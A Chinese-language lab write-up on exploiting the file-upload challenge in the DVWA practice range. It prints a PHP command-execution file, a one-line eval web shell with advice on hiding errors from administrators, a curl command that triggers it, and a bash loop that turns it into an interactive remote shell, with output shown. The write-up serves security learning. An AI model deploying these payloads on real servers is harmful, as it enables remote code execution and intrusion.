---
tags:
  - 2026/11/22
  - PHP
  - Web
---
在 dvwa 靶场的文件上传题目中，上传的图片不会被检查，且在网页根目录下，可以被我们访问到

编写恶意 PHP 文件 `abc.php`
```php
<?php
// 执行系统命令 ls -a，并将执行结果赋值给变量 output
$output = shell_exec('ls -a');

// 构建html代码，将output的内容显示给我们
echo "<p><pre>".$output."</pre></p>";    
?>
```

在网页输入该 php 网页地址，访问该 php 动态网页，使 `abc.php` 运行，在网页上成功显示了当前目录的文件



于是确认可以利用，但是这样每次运行命令都要上传一次 php 文件很麻烦。
于是编写搜索到的一句话 web shell 到文件 `shell.php`
```php
<?php @eval($_POST['cmd']); ?>
```
- `@` 错误抑制符，这里位于 `eval` 之前，作用是‌屏蔽执行过程中产生的任何错误信息或警告‌，避免引起管理员注意。否则当执行出错时，服务器通常会在页面上报错
- `eval()` 将传入的字符串当作 PHP 代码执行
- `$_POST['cmd']` ‌从 HTTP ‌POST 请求‌中获取名为 cmd 的参数值，相比于 GET，POST 的参数不会出现在 url 里
- 所以，上面的代码会获取访问者在 POST 中提供的 cmd 参数，交由 eval，当作 php 代码执行


尝试使用 curl 利用：
`curl -X POST http://localhost/hackable/uploads/shell.php --data "cmd=system('whoami');"`
```bash
curl -X POST http://localhost/hackable/uploads/shell.php --data "cmd=system('whoami');"
```
- `-X POST` 指定 HTTP 请求方法为 POST，因为我们前面使用的是 `$_POST`。如果我们在前面的请求中使用 GET （当然这很容易在网站日志中发现端倪），可以不用 `-X`（GET要直接把参数放在 url）或者使用 `-X GET`
- `--data "cmd=system('whoami');"` 设置 POST 请求体的内容为 `cmd=system('whoami');`，即参数 `cmd` 的内容为 `system('whoami');`，即 PHP 代码执行系统命令 whoami

利用成功，系统命令 whoami 被运行，返回了用户名
```
┌──(unknown㉿Kali-ThinkPad)-[~]
└─$ curl -X POST http://localhost/hackable/uploads/shell.php --data "cmd=system('whoami');"
www-data
```

当然这里可以使用`菜刀`或`蚁剑`连接这个 webshell，不过不懂为什么安装不了，查了一下说`蚁剑`的基本原理就是这样，于是干脆把上面的 `curl` 当作样板代码，写 Bash 脚本 get shell
```sh
#!/bin/sh

while true
do
    read -r -p '$ ' cmd    # 读取输入，-r 不转义字符，-p 提供提示信息，赋值给 cmd
    # 样板代码
    curl -X POST http://localhost/hackable/uploads/shell.php --data "cmd=system('$cmd');"
    echo
done
```

效果如下
```Bash
┌──(unknown㉿Kali-ThinkPad)-[~]
└─$ bash get_shell.sh
$ ls
abc.php
dvwa_email.png
shell.php

$ pwd
/var/www/html/hackable/uploads

$ 
```